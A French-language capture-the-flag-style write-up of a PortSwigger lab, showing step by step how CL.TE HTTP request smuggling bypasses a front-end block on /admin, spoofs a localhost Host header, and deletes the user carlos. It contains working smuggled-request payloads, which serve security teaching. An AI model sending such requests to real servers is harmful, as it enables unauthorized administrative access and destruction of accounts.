---
icon: right-left
---

# Contournement de sécurité front-end (CL.TE)

### Exploiting HTTP request smuggling to bypass front-end security controls, CL.TE vulnerability

{% embed url="https://portswigger.net/web-security/request-smuggling/exploiting/lab-bypass-front-end-controls-cl-te" %}

Le lab utilise un serveur **front-end** et un **back-end**.\
Le front-end **ne prend pas en charge le chunked encoding**, tandis que le back-end, lui, l’accepte.\
L’accès au panneau d’administration situé à **/admin** est bloqué par le front-end.

L’objectif est de **smuggler une requête** vers le back-end permettant d’accéder au panneau d’administration, puis de **supprimer l’utilisateur carlos**.

<figure><img src="../../.gitbook/assets/{0A29A2DA-3ED1-4BC9-BCE7-4A3811578253}.png" alt=""><figcaption></figcaption></figure>

#### **1. Vérification de la vulnérabilité CL.TE**

Le front-end interprète le _Content-Length_, tandis que le back-end utilise _Transfer-Encoding_.

Payload de base CL.TE :

```http
POST / HTTP/1.1
Host: 0ac60019037ec46481921b6200bb00d7.web-security-academy.net
Content-Length: 5
Transfer-Encoding: chunked

0


```

Cela renvoie un **200**, ce qui confirme que le back-end prend en compte `Transfer-Encoding`.

<figure><img src="../../.gitbook/assets/{0FD189D5-7E19-4DEE-97B1-41AD97515D6C}.png" alt=""><figcaption></figcaption></figure>

#### **2. Injection d’une requête smuggled**

Lorsque l’on enchaîne ensuite une requête, le back-end lit la requête smuggled :

```http
Content-Length: 33
Transfer-Encoding: chunked

0

GET /admin HTTP/1.1
Test: A
```

Le back-end répond que **seuls les utilisateurs locaux** peuvent accéder à /admin.

<figure><img src="../../.gitbook/assets/{300750AC-740C-4C8F-9C2C-9A0A0BE49D15}.png" alt=""><figcaption></figcaption></figure>

#### **3. Usurpation du host pour paraître local**

Pour contourner la restriction, il faut que le back-end croie que la requête provient de _localhost_.

Tentative initiale :

```http
POST / HTTP/1.1
Host: 0ac60019037ec46481921b6200bb00d7.web-security-academy.net
Content-Length: 41
Transfer-Encoding: chunked

0

GET /admin HTTP/1.1
Host: localhost
```

Mais le serveur renvoie :

```json
{
 "error":"Duplicate header names are not allowed"
}
```

Le back-end n’interprète donc pas cette requête comme une nouvelle requête complète.

### **4. Construction d’une requête smuggled correcte**

On ajoute un `Content-Length` dans la requête smuggled, afin qu’elle soit traitée correctement :

```http
POST / HTTP/1.1
Host: 0ac60019037ec46481921b6200bb00d7.web-security-academy.net
Content-Length: 73
Transfer-Encoding: chunked

0

GET /admin HTTP/1.1
Host: 127.0.0.1
Content-Length: 9

test=test
```

Pour que le back-end lise correctement la requête, on ajuste la taille :

```http
Content-Length: 10
```

La requête complète envoyée au front-end devient alors :

```http
POST / HTTP/1.1
Host: 0ac60019037ec46481921b6200bb00d7.web-security-academy.net
Content-Length: 73
Transfer-Encoding: chunked

0

GET /admin HTTP/1.1
Host: localhost
Content-Length: 10

test=test
```

<figure><img src="../../.gitbook/assets/{701E405D-1ECB-4E69-926C-E59B0ED6483B}.png" alt=""><figcaption></figcaption></figure>

#### **5. Suppression de l’utilisateur carlos**

Il suffit maintenant de remplacer la ligne GET par l’appel à la suppression :

```http
Content-Length: 97
Transfer-Encoding: chunked

0

GET /admin/delete?username=carlos HTTP/1.1
Host: localhost
Content-Length: 10

test=test
```

<figure><img src="../../.gitbook/assets/{83660781-1F24-46E5-90EE-65BE92F97165}.png" alt=""><figcaption></figcaption></figure>
